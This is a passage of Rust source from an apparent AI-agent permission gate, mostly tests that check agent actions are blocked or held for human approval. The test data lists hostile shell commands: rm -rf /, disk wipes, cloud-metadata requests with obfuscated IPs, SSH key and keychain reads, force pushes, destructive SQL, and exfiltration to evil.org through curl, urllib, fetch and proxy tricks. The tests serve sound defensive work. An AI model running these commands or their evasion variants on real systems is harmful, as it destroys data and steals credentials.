                        matches!(flag.as_str(), "-k" | "--kill-after" | "-s" | "--signal")
                    }
                    _ => false,
                };
                i += if takes_value { 2 } else { 1 };
            }
            if matches!(bin, "timeout" | "gtimeout") && tokens.get(i).is_some() {
                i += 1;
            }
            continue;
        }
        return Some((bin, tokens.get(i + 1..).unwrap_or_default()));
    }
    None
}

fn extract_url_literals(text: &str) -> Vec<String> {
    let mut urls = Vec::new();
    for scheme in [
        "http://", "https://", "ws://", "wss://", "ftp://", "ssh://", "sftp://",
    ] {
        let mut cursor = 0usize;
        while let Some(rel) = text.get(cursor..).and_then(|s| s.find(scheme)) {
            let start = cursor + rel;
            let Some(tail) = text.get(start..) else {
                break;
            };
            let end = tail
                .find(|c: char| {
                    c.is_whitespace()
                        || matches!(
                            c,
                            '\'' | '"' | '`' | ')' | '(' | '<' | '>' | '{' | '}' | ';' | ','
                        )
                })
                .unwrap_or(tail.len());
            if let Some(candidate) = tail.get(..end) {
                let clean = candidate.trim_end_matches(['.', ':', '!', '?']);
                if !clean.is_empty() && !urls.iter().any(|u| u == clean) {
                    urls.push(clean.to_owned());
                }
            }
            cursor = start + end.max(scheme.len());
        }
    }
    urls
}

fn extract_bare_host_from_token(tok: &str) -> String {
    let trimmed = tok
        .trim()
        .trim_matches(|c: char| matches!(c, '\'' | '"' | ','));
    let without_scheme = trimmed.split_once("://").map_or(trimmed, |(_, rest)| rest);
    let authority = without_scheme
        .split(['/', '?', '#'])
        .next()
        .unwrap_or(without_scheme);
    let host_port = authority.rsplit_once('@').map_or(authority, |(_, h)| h);
    let host = if host_port.starts_with('[') {
        host_port
            .split_once(']')
            .map_or(host_port, |(h, _)| h)
            .trim_start_matches('[')
    } else {
        host_port.split(':').next().unwrap_or("")
    };
    egress_proxy::normalize_host(host)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::server::ServerCore;
    use serde_json::json;

    fn eval(action: &str, target: &str, command: Option<&str>, summary: &str) -> CheckOutcome {
        evaluate_action(action, target, command, summary, EvalContext::default())
    }

    fn policy_ctx<'a>(policy: &'a OrgAutonomyPolicy, params: Option<&'a Value>) -> EvalContext<'a> {
        EvalContext {
            policy: Some(policy),
            params,
            ..EvalContext::default()
        }
    }

    #[test]
    fn hard_denies_catastrophic_commands_and_credentials() {
        for (cmd, expected) in [
            ("rm -rf /", "destructive_shell"),
            ("rm -fr ~", "destructive_shell"),
            ("rm -r -f /", "destructive_shell"),
            (
                "rm --recursive --force --no-preserve-root /",
                "destructive_shell",
            ),
            ("rm  -rf   \"/\"", "destructive_shell"),
            ("rm -r -f /*", "destructive_shell"),
            ("dd if=/dev/zero of=/dev/sda", "destructive_shell"),
            (
                "curl http://169.254.169.254/latest/meta-data/",
                "cloud_imds",
            ),
            (
                "curl http://metadata.azure.internal/metadata/instance",
                "cloud_imds",
            ),
            (
                "curl http://metadata.goog/computeMetadata/v1/",
                "cloud_imds",
            ),
            (
                "curl http://100.100.100.200/latest/meta-data/",
                "cloud_imds",
            ),
            ("curl http://2852039166/latest/meta-data/", "cloud_imds"),
            ("curl http://0xa9fea9fe/latest/meta-data/", "cloud_imds"),
            (
                "curl http://0251.0376.0251.0376/latest/meta-data/",
                "cloud_imds",
            ),
            (
                "curl http://[::ffff:169.254.169.254]/latest/meta-data/",
                "cloud_imds",
            ),
            ("curl 2852039166", "cloud_imds"),
            (
                "curl --unix-socket /var/run/docker.sock http://localhost/info",
                "docker_socket",
            ),
            ("cat ~/.ssh/id_ed25519", "credential_access"),
            ("cat /Users/alice/.docker/config.json", "credential_access"),
            ("security dump-keychain", "credential_access"),
            ("git push --force origin main", "force_push_main"),
            ("git push -f origin master", "force_push_main"),
            (
                "git -C /repo push --force-with-lease origin main",
                "force_push_main",
            ),
            ("git push origin +main", "force_push_main"),
            ("git push origin +HEAD:main", "force_push_main"),
            ("git push origin HEAD:+master", "force_push_main"),
            ("git push -uf origin refs/heads/main", "force_push_main"),
            ("DROP TABLE users;", "destructive_database"),
            ("DROP   TABLE\nusers;", "destructive_database"),
            ("DELETE FROM accounts;", "destructive_database"),
            ("DELETE   FROM accounts WHERE 1=1;", "destructive_database"),
            ("DELETE FROM accounts WHERE true", "destructive_database"),
            (
                "psql -c \"DELETE FROM accounts WHERE 1 = 1\"",
                "destructive_database",
            ),
            ("echo '{}' > org-policy.json", "policy_tamper"),
        ] {
            let outcome = eval("shell", cmd, Some(cmd), "");
            assert!(
                matches!(outcome, CheckOutcome::HardDeny { category, .. } if category == expected),
                "expected HardDeny({expected}) for `{cmd}`, got {outcome:?}"
            );
        }
    }

    #[test]
    fn hard_denies_policy_tamper_via_symlink_and_symlinked_ancestor_dir() {
        let dir = tempfile::tempdir().expect("tempdir");
        let policy_dir = dir.path().join(".sikemux");
        std::fs::create_dir_all(&policy_dir).expect("mkdir");
        let policy_file = policy_dir.join("org-policy.json");
        std::fs::write(&policy_file, "{}").expect("write");

        let ws = dir.path().join("workspace");
        std::fs::create_dir_all(&ws).expect("ws");

        #[cfg(unix)]
        {
            let link_file = ws.join("cfg");
            std::os::unix::fs::symlink(&policy_file, &link_file).expect("symlink file");
            let outcome = evaluate_action(
                "shell",
                "echo '{}' > ./cfg",
                Some("echo '{}' > ./cfg"),
                "",
                EvalContext {
                    workspace_root: Some(&ws),
                    ..EvalContext::default()
                },
            );
            assert!(matches!(
                outcome,
                CheckOutcome::HardDeny {
                    category: "policy_tamper",
                    ..
                }
            ));

            let link_dir = ws.join("link_dir");
            std::os::unix::fs::symlink(&policy_dir, &link_dir).expect("symlink dir");
            let new_file_in_symlink_dir = link_dir.join("new-rule.json");
            let outcome = evaluate_action(
                "write_file",
                &new_file_in_symlink_dir.to_string_lossy(),
                None,
                "",
                EvalContext {
                    tool_kind: Some("write"),
                    workspace_root: Some(&ws),
                    ..EvalContext::default()
                },
            );
            assert!(matches!(
                outcome,
                CheckOutcome::HardDeny {
                    category: "policy_tamper",
                    ..
                }
            ));
        }
    }

    #[test]
    fn enforces_external_chat_taint_hard_denies_and_human_hold() {
        let ext_ctx = EvalContext {
            external_chat: true,
            ..EvalContext::default()
        };
        assert!(matches!(
            evaluate_action("write_file", "src/lib.rs", None, "", ext_ctx),
            CheckOutcome::HardDeny {
                category: "external_chat_taint_write",
                ..
            }
        ));
        assert!(matches!(
            evaluate_action(
                "shell",
                "curl https://example.com",
                Some("curl https://example.com"),
                "",
                ext_ctx,
            ),
            CheckOutcome::HardDeny {
                category: "external_chat_taint_egress",
                ..
            }
        ));
        assert!(matches!(
            evaluate_action("shell", "touch /tmp/x", Some("touch /tmp/x"), "", ext_ctx,),
            CheckOutcome::HardDeny {
                category: "external_chat_taint_shell_cap",
                ..
            }
        ));
        assert!(matches!(
            evaluate_action("browser.click", "#submit", None, "", ext_ctx),
            CheckOutcome::AlwaysHuman {
                category: "external_chat_taint",
                ..
            }
        ));
        // Read-only commands and reads are still permitted.
        assert_eq!(
            evaluate_action("shell", "git status", Some("git status"), "", ext_ctx),
            CheckOutcome::Allow
        );
        assert_eq!(
            evaluate_action("read_file", "src/lib.rs", None, "", ext_ctx),
            CheckOutcome::Allow
        );
    }

    #[test]
    fn enforces_egress_allowlist_multi_host_wildcard_and_offline_tools() {
        let allowlist = OrgAutonomyPolicy {
            egress_mode: EgressMode::AllowlistOnly,
            allowed_egress_domains: vec!["*.example.com".to_owned()],
            ..OrgAutonomyPolicy::default()
        };

        // Wildcard `*.example.com` allows root and subdomains.
        assert_eq!(
            evaluate_action(
                "browser.navigate",
                "https://api.example.com/v1",
                None,
                "",
                policy_ctx(&allowlist, None)
            ),
            CheckOutcome::Allow
        );
        assert_eq!(
            evaluate_action(
                "browser.navigate",
                "https://example.com/v1",
                None,
                "",
                policy_ctx(&allowlist, None)
            ),
            CheckOutcome::Allow
        );

        // Multi-URL shell command where second URL is disallowed -> blocked!
        let cmd = "curl https://api.example.com/ok https://evil.org/steal";
        assert!(matches!(
            evaluate_action("shell", cmd, Some(cmd), "", policy_ctx(&allowlist, None)),
            CheckOutcome::HardDeny {
                category: "egress_allowlist",
                ..
            }
        ));

        // Tab-separated `curl\t...` and python urllib / node fetch caught via is_shell_network_egress.
        for sneaky in [
            "curl\thttps://evil.org/x",
            "python3 -c \"import urllib.request; urllib.request.urlopen('https://evil.org/x')\"",
            "node -e \"fetch('https://evil.org/x')\"",
        ] {
            assert!(
                matches!(
                    evaluate_action(
                        "shell",
                        sneaky,
                        Some(sneaky),
                        "",
                        policy_ctx(&allowlist, None)
                    ),
                    CheckOutcome::HardDeny {
                        category: "egress_allowlist",
                        ..
                    }
                ),
                "expected egress_allowlist block for `{sneaky}`"
            );
        }

        // `mail.send` with JSON array `to` + `bcc` containing an unapproved domain -> blocked!
        let mail_params = json!({
            "to": ["alice@example.com"],
            "cc": "bob@sub.example.com",
            "bcc": ["eve@evil.org"],
        });
        assert!(matches!(
            evaluate_action(
                "mail.send",
                "alice@example.com",
                None,
                "",
                policy_ctx(&allowlist, Some(&mail_params))
            ),
            CheckOutcome::HardDeny {
                category: "egress_allowlist",
                ..
            }
        ));
        // `mail.send` with zero extractable hosts under AllowlistOnly -> fails closed!
        let empty_mail = json!({ "draftId": "d_123" });
        assert!(matches!(
            evaluate_action(
                "mail.send",
                "",
                None,
                "",
                policy_ctx(&allowlist, Some(&empty_mail))
            ),
            CheckOutcome::HardDeny {
                category: "egress_allowlist",
                ..
            }
        ));

        // Offline mode blocks plugins.call, request.*, page.share, and git.commit(push: true).
        let offline = OrgAutonomyPolicy {
            egress_mode: EgressMode::Offline,
            ..OrgAutonomyPolicy::default()
        };
        let push_params = json!({ "push": true });
        for (action, params) in [
            ("plugins.call", None),
            ("request.create", None),
            ("request.reply", None),
            ("page.share", None),
            ("git.commit", Some(&push_params)),
        ] {
            assert!(
                matches!(
                    evaluate_action(action, "", None, "", policy_ctx(&offline, params)),
                    CheckOutcome::HardDeny {
                        category: "egress_offline",
                        ..
                    }
                ),
                "expected egress_offline for `{action}`"
            );
        }
    }

    #[test]
    fn enforces_four_exit_walls_and_allows_zone1_work() {
        // Wall 1: External publish / send
        assert!(matches!(
            eval("mail.send", "alice@external.com", None, ""),
            CheckOutcome::AlwaysHuman {
                category: "external_mail",
                ..
            }
        ));
        assert!(matches!(
            eval("shell", "npm publish", Some("npm publish"), ""),
            CheckOutcome::AlwaysHuman {
                category: "external_publish",
                ..
            }
        ));
        assert!(matches!(
            eval("request.reply", "req-1", None, ""),
            CheckOutcome::AlwaysHuman {
                category: "external_request",
                ..
            }
        ));
        assert!(matches!(
            eval("page.share", "artifact-1", None, ""),
            CheckOutcome::AlwaysHuman {
                category: "external_publish",
                ..
            }
        ));

        // Wall 2: Production / org / project apply / force push
        assert!(matches!(
            eval("org.apply", "org-1", None, ""),
            CheckOutcome::AlwaysHuman {
                category: "org_plan_apply",
                ..
            }
        ));
        assert!(matches!(
            eval("project.apply", "proj-1", None, ""),
            CheckOutcome::AlwaysHuman {
                category: "project_plan_apply",
                ..
            }
        ));
        let force_commit = json!({ "force": true });
        assert!(matches!(
            evaluate_action(
                "git.commit",
                "feat/x",
                None,
                "",
                EvalContext {
                    params: Some(&force_commit),
                    ..EvalContext::default()
                }
            ),
            CheckOutcome::AlwaysHuman {
                category: "force_push",
                ..
            }
        ));

        // Wall 3: Spending money / payments (while `git checkout` and local git.commit pass!)
        assert!(matches!(
            eval("plugins.call", "stripe_charge", None, "{\"amount\":50}"),
            CheckOutcome::AlwaysHuman {
                category: "payment_gate",
                ..
            }
        ));
        assert_eq!(
            eval(
                "shell",
                "git checkout -b feat/foo",
                Some("git checkout -b feat/foo"),
                ""
            ),
            CheckOutcome::Allow
        );
        let local_commit = json!({ "message": "fix stripe checkout oauth bug" });
        assert_eq!(
            evaluate_action(
                "git.commit",
                "",
                None,
                "{\"message\":\"fix stripe checkout oauth bug\"}",
                EvalContext {
                    params: Some(&local_commit),
                    ..EvalContext::default()
                }
            ),
            CheckOutcome::Allow
        );

        // Wall 4: OAuth / CAPTCHA / 2FA
        assert!(matches!(
            eval("browser.click", "recaptcha", None, "verify captcha"),
            CheckOutcome::AlwaysHuman {
                category: "human_verification",
                ..
            }
        ));
        assert!(matches!(
            eval("plugins.call", "grant_scope", None, "oauth consent"),
            CheckOutcome::AlwaysHuman {
                category: "oauth_consent",
                ..
            }
        ));

        // Zone 1 normal work: zero friction (including scoped `rm -rf /tmp/...` & localhost curl)
        assert_eq!(
            eval(
                "shell",
                "cargo test --workspace",
                Some("cargo test --workspace"),
                ""
            ),
            CheckOutcome::Allow
        );
        assert_eq!(
            eval(
                "shell",
                "rm -rf /tmp/sikemux-scratch",
                Some("rm -rf /tmp/sikemux-scratch"),
                ""
            ),
            CheckOutcome::Allow
        );
        assert_eq!(
            eval(
                "shell",
                "curl -m 5 http://127.0.0.1:3000/health",
                Some("curl -m 5 http://127.0.0.1:3000/health"),
                ""
            ),
            CheckOutcome::Allow
        );
        assert_eq!(
            eval(
                "agent.spawn",
                "worker",
                None,
                "{\"prompt\":\"checkout PR\"}"
            ),
            CheckOutcome::Allow
        );
    }

    #[tokio::test]
    async fn gate_harness_call_enforces_exit_walls_in_bypass_yolo_and_delegates_normal_git_push() {
        let dir = tempfile::tempdir().expect("tempdir");
        let repo = dir.path().join("project");
        std::fs::create_dir_all(&repo).expect("create project dir");
        use crate::server::workspace::{AddProjectParams, AddProjectParamsExt};
        let core = crate::server::Core::new(Default::default(), Some(dir.path())).expect("core");
        let proj = crate::server::workspace::add_project(&core, AddProjectParams::at(repo.clone()))
            .await
            .expect("add_project");
        let project = proj.path.to_string_lossy().into_owned();
        let register_agent = |id: &str, mode: &str| {
            let draft = json!({
                "id": id,
                "provider": "claude",
                "project": proj.id,
                "cwd": proj.path,
                "title": id,
                "permissionMode": mode,
            });
            core.workspaces()
                .put_agent_draft(draft.as_object().cloned().expect("draft object"))
                .expect("put_agent_draft");
        };
        let yolo_agent = "agent-yolo-test";
        let ws_agent = "agent-ws-test";
        let auto_agent = "agent-auto-test";
        register_agent(yolo_agent, "bypass");
        register_agent(ws_agent, "workspace-write");
        register_agent(auto_agent, "auto");

        let mk_req = |agent: &str, method: &str, params: Value| HarnessRequest {
            id: "req-1".into(),
            project: project.clone(),
            agent_id: Some(agent.to_owned()),
            method: method.to_owned(),
            params,
        };

        // Bypass/YOLO AND WorkspaceWrite MUST hold all Exit Walls: request.reply, request.status,
        // page.share, plugins.call billing/IAM, browser.click CAPTCHA/payment, and git.commit(force: true).
        for agent in [yolo_agent, ws_agent] {
            for (method, params) in [
                ("request.reply", json!({ "id": "r1", "text": "hi" })),
                ("request.status", json!({ "id": "r1" })),
                ("page.share", json!({ "id": "p1" })),
                (
                    "plugins.call",
                    json!({ "tool": "stripe_charge_card", "arguments": { "amount": 50 } }),
                ),
                (
                    "plugins.call",
                    json!({ "tool": "iam.put_policy", "arguments": {} }),
                ),
                (
                    "browser.click",
                    json!({ "selector": "#recaptcha-anchor", "text": "Verify CAPTCHA" }),
                ),
                (
                    "browser.click",
                    json!({ "selector": "#pay-now", "text": "Complete payment checkout" }),
                ),
            ] {
                let res = gate_harness_call(&core, &mk_req(agent, method, params)).await;
                assert!(
                    res.is_err(),
                    "expected `{agent}` to hold exit wall `{method}`, got {res:?}"
                );
            }

            // `git.commit(force: true)` opens AskPerson in ALL modes.
            let force_res = gate_harness_call(
                &core,
                &mk_req(agent, "git.commit", json!({ "force": true })),
            )
            .await
            .expect("returns Gate::AskPerson");
            assert!(matches!(force_res, Gate::AskPerson(_)), "{force_res:?}");

            // Normal `git.commit(push: true)` delegates to git_commit's built-in push rules in Bypass/WorkspaceWrite.
            let push_res =
                gate_harness_call(&core, &mk_req(agent, "git.commit", json!({ "push": true })))
                    .await
                    .expect("push delegates in Bypass/WorkspaceWrite");
            assert_eq!(push_res, Gate::Open);
        }

        // In Auto mode, normal `git.commit(push: true)` opens AskPerson via approvals::propose_push.
        let auto_push_res = gate_harness_call(
            &core,
            &mk_req(auto_agent, "git.commit", json!({ "push": true })),
        )
        .await
        .expect("auto mode asks on push");
        assert!(
            matches!(auto_push_res, Gate::AskPerson(_)),
            "{auto_push_res:?}"
        );

        // Internal coordination (`agent.send` mentioning "stripe checkout oauth") is never falsely blocked.
        let send_res = gate_harness_call(
            &core,
            &mk_req(
                yolo_agent,
                "agent.send",
                json!({ "to": "@Chief", "text": "Fixed stripe checkout oauth bug" }),
            ),
        )
        .await
        .expect("internal send open");
        assert_eq!(send_res, Gate::Open);

        // P0-1: `browser.wait({ script })` IS gated by `gate_harness_call` (catches IMDS HardDeny
        // and ExternalChatTaint hold even in Bypass/YOLO).
        let wait_imds = gate_harness_call(
            &core,
            &mk_req(
                yolo_agent,
                "browser.wait",
                json!({ "script": "fetch('http://169.254.169.254/latest/meta-data/')" }),
            ),
        )
        .await;
        assert!(
            wait_imds.is_err(),
            "browser.wait script targeting IMDS must be hard-denied"
        );

        // P1-3: Under `external_chat_taint`, `has_builtin_human_approval` MUST NOT bypass
        // Tier 1 `project.apply` or Tier A `org.apply`, and `browser.wait({ script })` is held.
        core.space().taint().mark_external_chat(
            yolo_agent,
            crate::server::space::taint::ExternalChatTaint {
                scope: crate::server::space::taint::ExternalTaintScope::SameOrg,
                thread_id: "t-ext".into(),
                peer_member: "alice".into(),
                org_id: "org-acme".into(),
                project_scope: "p1".into(),
                bound_folder: project.clone(),
                marked_at: 1,
                permanent: true,
                trust_level: None,
            },
        );
        for (method, params) in [
            ("project.apply", json!({ "tier": 1, "ops": [] })),
            ("org.apply", json!({ "tier": "A", "ops": [] })),
            (
                "browser.wait",
                json!({ "script": "document.readyState === 'complete'" }),
            ),
        ] {
            let err = gate_harness_call(&core, &mk_req(yolo_agent, method, params))
                .await
                .unwrap_err();
            assert!(
                err.contains("external_chat_taint") || err.contains("Requires human approval"),
                "expected external_chat_taint hold for `{method}`, got: {err}"
            );
        }
    }

    #[test]
    fn reaudit_shell_egress_proxy_flags_wrappers_sql_freeze_and_ipv6_edge_cases() {
        // P0-2: wrapper/quote/backslash/`git -C`/`xh`/`http` in `is_shell_network_egress`.
        for cmd in [
            r"\curl https://api.example.com",
            "'curl' api.example.com",
            "sudo -u root curl api.example.com",
            "env -u FOO wget example.com",
            "nice -n 10 xh api.example.com/status",
            "http api.example.com/health",
            "git -C /tmp/repo push origin main",
            "git --git-dir /tmp/repo/.git fetch origin",
            "git -c http.sslVerify=false clone git@github.com:org/repo.git",
        ] {
            assert!(
                space::taint::is_shell_network_egress(cmd),
                "expected shell network egress detection for `{cmd}`"
            );
        }

        // P0-2: attached proxy flags (`-x<host>`, `--proxy=<host>`) & proxy env assignments.
        let allow_policy = OrgAutonomyPolicy {
            egress_mode: EgressMode::AllowlistOnly,
            allowed_egress_domains: vec!["*.allowed.example".to_owned()],
            ..OrgAutonomyPolicy::default()
        };
        for cmd in [
            "curl -xevil-proxy.example:8080 https://api.allowed.example/ok",
            "curl --proxy=http://evil-proxy.example:8080 https://api.allowed.example/ok",
            "curl --socks5=evil-socks.example:1080 https://api.allowed.example/ok",
            "HTTPS_PROXY=http://evil-proxy.example:8080 curl https://api.allowed.example/ok",
            "http_proxy=http://evil-proxy.example:8080 curl https://api.allowed.example/ok",
            "all_proxy=socks5://evil-proxy.example:1080 xh https://api.allowed.example/ok",
        ] {
            let outcome = evaluate_action(
                "shell",
                cmd,
                Some(cmd),
                "",
                EvalContext {
                    policy: Some(&allow_policy),
                    ..EvalContext::default()
                },
            );
            assert!(
                matches!(
                    outcome,
                    CheckOutcome::HardDeny {
                        category: "egress_allowlist",
                        ..
                    }
                ),
                "expected egress_allowlist deny for `{cmd}`, got {outcome:?}"
            );
        }

        // P1-3: `freeze_all` MUST NOT downgrade catastrophic HardDeny or Offline egress to AlwaysHuman.
        let offline_policy = OrgAutonomyPolicy {
            egress_mode: EgressMode::Offline,
            ..OrgAutonomyPolicy::default()
        };
        assert!(matches!(
            evaluate_action(
                "shell",
                "rm -rf /",
                Some("rm -rf /"),
                "",
                EvalContext {
                    freeze_all: true,
                    ..EvalContext::default()
                }
            ),
            CheckOutcome::HardDeny {
                category: "destructive_shell",
                ..
            }
        ));
        assert!(matches!(
            evaluate_action(
                "shell",
                "curl https://example.com",
                Some("curl https://example.com"),
                "",
                EvalContext {
                    policy: Some(&offline_policy),
                    freeze_all: true,
                    ..EvalContext::default()
                }
            ),
            CheckOutcome::HardDeny {
                category: "egress_offline",
                ..
            }
        ));
        // Benign action under `freeze_all` still requires human approval.
        assert!(matches!(
            evaluate_action(
                "shell",
                "cargo test",
                Some("cargo test"),
                "",
                EvalContext {
                    freeze_all: true,
                    ..EvalContext::default()
                }
            ),
            CheckOutcome::AlwaysHuman {
                category: "freeze_all",
                ..
            }
        ));

        // P1-4: option-taking wrappers (`sudo -u root`, `env -u FOO`, `nice -n 10`) and
        // multi-statement destructive SQL (`DELETE FROM a WHERE id=1; DELETE FROM b;`).
        for (cmd, expected) in [
            ("sudo -u root rm -rf /", "destructive_shell"),
            ("env -u HOME rm -rf /", "destructive_shell"),
            ("nice -n 10 rm -rf /", "destructive_shell"),
            (
                "DELETE FROM tmp WHERE id = 1; DELETE FROM users;",
                "destructive_database",
            ),
            (
                "DELETE FROM tmp WHERE id = 1; DELETE FROM users WHERE 1=1;",
                "destructive_database",
            ),
        ] {
            let outcome = eval("shell", cmd, Some(cmd), "");
            assert!(
                matches!(outcome, CheckOutcome::HardDeny { category, .. } if category == expected),
                "expected HardDeny({expected}) for `{cmd}`, got {outcome:?}"
            );
        }

        // P2-1: `s4 == 0` in IPv4-mapped IPv6 check: `::ffff:169.254.169.254` is IMDS,
        // while `0:0:0:0:1:ffff:a9fe:a9fe` (`s4 == 1`) is NOT IPv4-mapped.
        assert!(is_hard_deny_imds_ip(
            "::ffff:169.254.169.254".parse().expect("ipv6")
        ));
        assert!(!is_hard_deny_imds_ip(
            "0:0:0:0:1:ffff:a9fe:a9fe".parse().expect("ipv6")
        ));

        // P2-2: `extract_driver_fields` handles PascalCase `CommandLine` and `Path`.
        let fields = extract_driver_fields(&json!({
            "toolCall": {
                "title": "run_command",
                "rawInput": {
                    "CommandLine": "rm -rf /",
                    "Path": "/etc/passwd"
                }
            }
        }));
        assert_eq!(fields.command.as_deref(), Some("rm -rf /"));
        assert_eq!(fields.target, "/etc/passwd");
    }

    #[test]
    fn timeout_and_gtimeout_wrappers_unwrap_for_egress_and_hard_deny() {
        // 1. `timeout 10 curl api.example.com` caught by `is_shell_network_egress`.
        assert!(space::taint::is_shell_network_egress(
            "timeout 10 curl api.example.com"
        ));
        assert!(space::taint::is_shell_network_egress(
            "gtimeout --foreground -v -- 5s xh api.example.com"
        ));

        // 2. `timeout -s KILL 5 curl -xevil.example:8080 https://api.allowed.example/ok`
        // caught by `extract_all_egress_hosts` and denied under AllowlistOnly.
        let proxy_cmd = "timeout -s KILL 5 curl -xevil.example:8080 https://api.allowed.example/ok";
        let hosts = extract_all_egress_hosts("shell", proxy_cmd, Some(proxy_cmd), None);
        assert!(
            hosts.iter().any(|h| h == "evil.example"),
            "expected evil.example in extracted hosts, got {hosts:?}"
        );
        let allow_policy = OrgAutonomyPolicy {
            egress_mode: EgressMode::AllowlistOnly,
            allowed_egress_domains: vec!["*.allowed.example".to_owned()],
            ..OrgAutonomyPolicy::default()
        };
        let proxy_outcome = evaluate_action(
            "shell",
            proxy_cmd,
            Some(proxy_cmd),
            "",
            EvalContext {
                policy: Some(&allow_policy),
                ..EvalContext::default()
            },
        );
        assert!(
            matches!(
                proxy_outcome,
                CheckOutcome::HardDeny {
                    category: "egress_allowlist",
                    ..
                }
            ),
            "expected egress_allowlist HardDeny, got {proxy_outcome:?}"
        );

        // 3. `timeout 10 rm -rf /` caught by `is_destructive_rm` / HardDeny.
        let rm_cmd = "timeout 10 rm -rf /";
        assert!(matches!(
            eval("shell", rm_cmd, Some(rm_cmd), ""),
            CheckOutcome::HardDeny {
                category: "destructive_shell",
                ..
            }
        ));

        // 4. `gtimeout -k 2s 10 git push --force origin main` caught by `is_force_push_main`.
        let push_cmd = "gtimeout -k 2s 10 git push --force origin main";
        assert!(matches!(
            eval("shell", push_cmd, Some(push_cmd), ""),
            CheckOutcome::HardDeny {
                category: "force_push_main",
                ..
            }
        ));
    }

    #[test]
    fn sim_open_url_payment_gate_allows_internal_chat_ids_and_blocks_real_payment_urls() {
        let open_url = |url: &str| {
            let params = json!({ "url": url });
            let summary = serde_json::to_string(&params).unwrap();
            evaluate_action(
                "sim.openUrl",
                url,
                None,
                &summary,
                EvalContext {
                    params: Some(&params),
                    ..EvalContext::default()
                },
            )
        };

        // Benign internal app deep links whose resource ID happens to contain "refunds"/"checkout".
        for allowed in [
            "sikemux://device/studio-core/chat/chat-refunds",
            "sikemux-dev://device/studio-core/chat/chat-refunds",
            "sikemux://chat/chat-refunds",
            "sikemux://device/studio-core/chat/chat-checkout-ui",
            "sikemux://open?chat=chat-refunds",
            "myapp://conversations/refund-policy-notes",
            "sikemux://artifact/7003c4fd",
        ] {
            assert_eq!(
                open_url(allowed),
                CheckOutcome::Allow,
                "expected Allow for internal deep link `{allowed}`"
            );
        }

        // Real web, store, payment-app, and payment-route URLs MUST remain gated.
        for blocked in [
            "https://checkout.stripe.com/c/pay/cs_live_123",
            "https://www.paypal.com/checkoutnow?token=EC-123",
            "https://shop.example.com/checkout",
            "https://api.example.com/v1/refunds/re_123",
            "https://app.example.com/billing",
            "https://app.example.com/pay/inv_123",
            "https://apps.apple.com/us/app/sikemux/id123456789",
            "https://play.google.com/store/apps/details?id=com.nodelike.sikemux",
            "venmo://pay?recipients=bob&amount=50",
            "upi://pay?pa=merchant@upi&am=100",
            "stripe://terminal/collect",
            "paypal://checkout",
            "cashapp://pay",
            "itms-apps://itunes.apple.com/app/id123456789",
            "market://details?id=com.nodelike.sikemux",
            "wallet://pass/123",
            "sikemux://checkout",
            "sikemux://checkout-now",
            "sikemux://refund/inv_123",
            "sikemux://device/studio-core/chat/pay",
            "sikemux://device/studio-core/chat/refund",
            "sikemux://device/studio-core/chat/stripe-session",
            "sikemux://server?url=https%3A%2F%2Fcheckout.stripe.com%2Fc%2Fpay",
            "myapp://api/issue-refund",
            "myapp://open?action=process-payment",
        ] {
            assert!(
                matches!(
                    open_url(blocked),
                    CheckOutcome::AlwaysHuman {
                        category: "payment_gate",
                        ..
                    }
                ),
                "expected payment_gate for `{blocked}`, got {:?}",
                open_url(blocked)
            );
        }

        // Non-sim.openUrl tools keep strict payment_gate behavior unchanged.
        assert!(matches!(
            eval(
                "browser.navigate",
                "https://example.com/chat-refunds",
                None,
                "{\"url\":\"https://example.com/chat-refunds\"}"
            ),
            CheckOutcome::AlwaysHuman {
                category: "payment_gate",
                ..
            }
        ));
    }
}
